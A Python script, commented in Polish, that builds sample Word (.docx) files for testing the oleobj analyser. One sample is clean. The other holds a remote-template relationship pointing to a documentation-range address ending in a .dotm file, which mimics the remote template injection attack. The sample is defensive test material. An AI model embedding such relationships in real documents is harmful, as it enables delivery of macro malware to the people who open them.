#!/usr/bin/env python3
# skill: oleobj
# danaco-id: danaco-id-0078
# program: oleobj
# plik: scripts/zbuduj-probki.py
"""Tworzy w bieżącym katalogu próbne dokumenty OOXML do sprawdzenia oleobj bez prawdziwych załączników.

Użycie: zbuduj-probki.py [bez-makr|szablon-zdalny|wszystkie]
  bez-makr        pismo.docx: poprawny dokument Word bez makr i relacji zewnętrznych
  szablon-zdalny  szablon-zdalny.docx: relacja attachedTemplate do adresu http (wzorzec ataku
                  zdalnym szablonem); adres z puli dokumentacyjnej 203.0.113.0/24
"""
import sys
import zipfile

TYPY = ('<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        '<Default Extension="xml" ContentType="application/xml"/>'
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
        '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.'
        'wordprocessingml.document.main+xml"/></Types>')
RELACJE = ('<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
           '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/'
           'officeDocument" Target="word/document.xml"/></Relationships>')
DOKUMENT = ('<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
            '<w:body><w:p><w:r><w:t>Faktura</w:t></w:r></w:p></w:body></w:document>')
SZABLON = ('<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
           '<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/'
           'attachedTemplate" Target="http://203.0.113.5/szablon.dotm" TargetMode="External"/></Relationships>')


def zapisz(nazwa, zdalny):
    with zipfile.ZipFile(nazwa, "w") as z:
        z.writestr("[Content_Types].xml", TYPY)
        z.writestr("_rels/.rels", RELACJE)
        z.writestr("word/document.xml", DOKUMENT)
        if zdalny:
            z.writestr("word/_rels/settings.xml.rels", SZABLON)
    print(nazwa)


def main():
    rodzaj = sys.argv[1] if len(sys.argv) > 1 else "wszystkie"
    if rodzaj not in ("bez-makr", "szablon-zdalny", "wszystkie"):
        sys.exit(__doc__)
    if rodzaj in ("bez-makr", "wszystkie"):
        zapisz("pismo.docx", False)
    if rodzaj in ("szablon-zdalny", "wszystkie"):
        zapisz("szablon-zdalny.docx", True)


if __name__ == "__main__":
    main()

# © 2025–2026 Danaco Holding Group Sp. z o.o. Wszelkie prawa zastrzeżone.
# Skill `oleobj` · danaco-id-0078 · plik `scripts/zbuduj-probki.py`
